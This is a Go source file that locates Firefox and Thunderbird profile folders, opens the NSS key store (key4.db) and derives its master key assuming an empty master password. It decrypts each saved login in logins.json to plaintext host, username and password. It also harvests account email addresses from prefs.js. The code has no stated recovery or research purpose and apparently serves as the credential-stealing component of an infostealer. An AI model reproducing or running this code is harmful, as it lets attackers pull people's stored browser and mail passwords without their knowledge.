package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/des"
	"crypto/hmac"
	"crypto/sha1"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
)

var ckaID = []byte{0xf8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1}

const (
	oidPbeSha1Des3 = "1.2.840.113549.1.12.5.1.3"
	oidPbes2       = "1.2.840.113549.1.5.13"
	oidPbkdf2      = "1.2.840.113549.1.5.12"
	oidAes256Cbc   = "2.16.840.1.101.3.4.1.42"
)

type der struct {
	tag byte
	val []byte
}

func derRead(b []byte) (byte, []byte, []byte, error) {
	if len(b) < 2 {
		return 0, nil, nil, errors.New("short")
	}
	t := b[0]
	l := int(b[1])
	i := 2
	if l&0x80 != 0 {
		n := l & 0x7f
		if n == 0 || n > 3 || len(b) < 2+n {
			return 0, nil, nil, errors.New("len")
		}
		l = 0
		for k := 0; k < n; k++ {
			l = l<<8 | int(b[2+k])
		}
		i = 2 + n
	}
	if l < 0 || i+l > len(b) {
		return 0, nil, nil, errors.New("bounds")
	}
	return t, b[i : i+l], b[i+l:], nil
}

func derSeq(b []byte) ([]der, error) {
	t, v, _, err := derRead(b)
	if err != nil {
		return nil, err
	}
	if t != 0x30 {
		return nil, errors.New("not seq")
	}
	var out []der
	for len(v) > 0 {
		tt, vv, rest, err := derRead(v)
		if err != nil {
			return nil, err
		}
		out = append(out, der{tt, vv})
		v = rest
	}
	return out, nil
}

func derInt(b []byte) int {
	n := 0
	for _, c := range b {
		n = n<<8 | int(c)
	}
	return n
}

func pbkdf2sha256(pw, salt []byte, iter, n int) []byte {
	var out []byte
	for block := 1; len(out) < n; block++ {
		h := hmac.New(sha256.New, pw)
		h.Write(salt)
		h.Write([]byte{byte(block >> 24), byte(block >> 16), byte(block >> 8), byte(block)})
		u := h.Sum(nil)
		t := make([]byte, len(u))
		copy(t, u)
		for i := 1; i < iter; i++ {
			h = hmac.New(sha256.New, pw)
			h.Write(u)
			u = h.Sum(nil)
			for j := range t {
				t[j] ^= u[j]
			}
		}
		out = append(out, t...)
	}
	return out[:n]
}

func mozKeys(globalSalt, master, entrySalt []byte) ([]byte, []byte) {
	hp := sha1.Sum(append(append([]byte{}, globalSalt...), master...))
	pes := make([]byte, 20)
	copy(pes, entrySalt)
	chp := sha1.Sum(append(append([]byte{}, hp[:]...), entrySalt...))
	mac := func(parts ...[]byte) []byte {
		m := hmac.New(sha1.New, chp[:])
		for _, p := range parts {
			m.Write(p)
		}
		return m.Sum(nil)
	}
	k1 := mac(pes, entrySalt)
	tk := mac(pes)
	k2 := mac(tk, entrySalt)
	k := append(k1, k2...)
	return k[:24], k[len(k)-8:]
}

func moz3des(globalSalt, master, entrySalt, ct []byte) ([]byte, error) {
	key, iv := mozKeys(globalSalt, master, entrySalt)
	blk, err := des.NewTripleDESCipher(key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, len(ct))
	cipher.NewCBCDecrypter(blk, iv).CryptBlocks(out, ct)
	return out, nil
}

func pbeDecrypt(blob, globalSalt, master []byte) ([]byte, string, error) {
	outer, err := derSeq(blob)
	if err != nil || len(outer) < 2 {
		return nil, "", errors.New("bad pbe")
	}
	alg, err := derSeq(append([]byte{0x30}, outer[0].val...))
	if err != nil || len(alg) < 2 {
		return nil, "", errors.New("bad alg")
	}
	oid := string(alg[0].val)
	ct := outer[1].val
	switch oid {
	case oidPbeSha1Des3:
		par, err := derSeq(append([]byte{0x30}, alg[1].val...))
		if err != nil || len(par) < 1 {
			return nil, oid, errors.New("bad par")
		}
		clear, err := moz3des(globalSalt, master, par[0].val, ct)
		return clear, oid, err
	case oidPbes2:
		p1, err := derSeq(append([]byte{0x30}, alg[1].val...))
		if err != nil || len(p1) < 2 {
			return nil, oid, errors.New("bad p1")
		}
		pk, err := derSeq(append([]byte{0x30}, p1[0].val...))
		if err != nil || len(pk) < 2 {
			return nil, oid, errors.New("bad pk")
		}
		in, err := derSeq(append([]byte{0x30}, pk[1].val...))
		if err != nil || len(in) < 3 {
			return nil, oid, errors.New("bad in")
		}
		k := sha1.Sum(append(append([]byte{}, globalSalt...), master...))
		dk := pbkdf2sha256(k[:], in[0].val, derInt(in[1].val), derInt(in[2].val))
		aesSeq, err := derSeq(append([]byte{0x30}, p1[1].val...))
		if err != nil || len(aesSeq) < 2 {
			return nil, oid, errors.New("bad aes")
		}
		iv := append([]byte{0x04, 0x0e}, aesSeq[1].val...)
		blk, err := aes.NewCipher(dk)
		if err != nil {
			return nil, oid, err
		}
		out := make([]byte, len(ct))
		cipher.NewCBCDecrypter(blk, iv).CryptBlocks(out, ct)
		return out, oid, nil
	}
	return nil, oid, errors.New("unknown oid")
}
func nssKey(dir string, master []byte) ([]byte, int, error) {
	db, err := sql.Open("sqlite", filepath.Join(dir, "key4.db"))
	if err != nil {
		return nil, 0, err
	}
	defer db.Close()
	var gs, it2 []byte
	if err := db.QueryRow("SELECT item1,item2 FROM metadata WHERE id='password'").Scan(&gs, &it2); err != nil {
		return nil, 0, err
	}
	clear, _, err := pbeDecrypt(it2, gs, master)
	if err != nil {
		return nil, 0, err
	}
	if !bytes.HasPrefix(clear, []byte("password-check")) {
		return nil, 0, errors.New("master pw")
	}
	rows, err := db.Query("SELECT a11,a102 FROM nssPrivate")
	if err != nil {
		return nil, 0, err
	}
	defer rows.Close()
	for rows.Next() {
		var a11, a102 []byte
		if err := rows.Scan(&a11, &a102); err != nil || a11 == nil {
			continue
		}
		if !bytes.Equal(a102, ckaID) {
			continue
		}
		pk, _, err := pbeDecrypt(a11, gs, master)
		if err != nil {
			return nil, 0, err
		}
		s1, err := derSeq(pk)
		if err != nil || len(s1) < 3 {
			return nil, 0, errors.New("bad priv")
		}
		inner, err := derSeq(append([]byte{0x30}, s1[2].val...))
		if err != nil || len(inner) < 4 {
			return nil, 0, errors.New("bad key")
		}
		switch len(inner[3].val) {
		case 32:
			return inner[3].val[:24], 8, nil
		case 48:
			return inner[3].val[:32], 16, nil
		}
		return nil, 0, errors.New("keylen")
	}
	return nil, 0, errors.New("no key")
}

func loginParts(b64 string) ([]byte, []byte, error) {
	raw, err := base64.StdEncoding.DecodeString(b64)
	if err != nil {
		return nil, nil, err
	}
	outer, err := derSeq(raw)
	if err != nil || len(outer) < 3 {
		return nil, nil, errors.New("bad login")
	}
	if !bytes.Equal(outer[0].val, ckaID) {
		return nil, nil, errors.New("other key")
	}
	alg, err := derSeq(append([]byte{0x30}, outer[1].val...))
	if err != nil || len(alg) < 2 {
		return nil, nil, errors.New("bad alg")
	}
	iv := alg[1].val
	if string(alg[0].val) == oidAes256Cbc {
		iv = append([]byte{0x04, 0x0e}, iv...)
	}
	return iv, outer[2].val, nil
}

func unpad(b []byte, bs int) []byte {
	if len(b) == 0 {
		return b
	}
	n := int(b[len(b)-1])
	if n <= 0 || n > bs || n > len(b) {
		return b
	}
	return b[:len(b)-n]
}

func decBlob(key, iv, ct []byte, bs int) []byte {
	if len(ct) == 0 || len(ct)%bs != 0 || len(iv) != bs {
		return nil
	}
	var blk cipher.Block
	var err error
	if bs == 16 {
		blk, err = aes.NewCipher(key)
	} else {
		blk, err = des.NewTripleDESCipher(key)
	}
	if err != nil {
		return nil
	}
	out := make([]byte, len(ct))
	cipher.NewCBCDecrypter(blk, iv).CryptBlocks(out, ct)
	return unpad(out, bs)
}

var userMailRe = regexp.MustCompile(`user_pref\("mail\.[^"]*\.(?:useremail|realuserName|userName)", "([^"]+@[^"]+)"\)`)

func nssAccounts(dir string, pr *bytes.Buffer) int {
	b, err := os.ReadFile(filepath.Join(dir, "prefs.js"))
	if err != nil {
		return 0
	}
	n := 0
	for _, m := range userMailRe.FindAllStringSubmatch(string(b), -1) {
		fmt.Fprintf(pr, "%s\t%s\t\n", m[1], "")
		n++
	}
	return n
}

type loginFile struct {
	Logins []struct {
		Host string `json:"hostname"`
		EU   string `json:"encryptedUsername"`
		EP   string `json:"encryptedPassword"`
	} `json:"logins"`
}

func nssDecryptProfile(dir string, pr *bytes.Buffer) int {
	lb, err := os.ReadFile(filepath.Join(dir, "logins.json"))
	if err != nil {
		return 0
	}
	var lf loginFile
	if json.Unmarshal(lb, &lf) != nil {
		return 0
	}
	key, bs, err := nssKey(dir, []byte(""))
	if err != nil || key == nil {
		return 0
	}
	n := 0
	for _, l := range lf.Logins {
		uiv, uct, e1 := loginParts(l.EU)
		piv, pct, e2 := loginParts(l.EP)
		if e1 != nil || e2 != nil {
			continue
		}
		p := decBlob(key, piv, pct, bs)
		if p == nil {
			continue
		}
		u := decBlob(key, uiv, uct, bs)
		fmt.Fprintf(pr, "%s\t%s\t%s\n", l.Host, string(u), string(p))
		n++
	}
	return n
}

func nssProfileDirs(base string) []string {
	var out []string
	if _, err := os.Stat(filepath.Join(base, "key4.db")); err == nil {
		out = append(out, base)
	}
	for _, sub := range []string{"Profiles", ""} {
		root := filepath.Join(base, sub)
		ents, err := os.ReadDir(root)
		if err != nil {
			continue
		}
		for _, e := range ents {
			if !e.IsDir() {
				continue
			}
			d := filepath.Join(root, e.Name())
			if _, err := os.Stat(filepath.Join(d, "key4.db")); err == nil {
				out = append(out, d)
			}
		}
	}
	return out
}
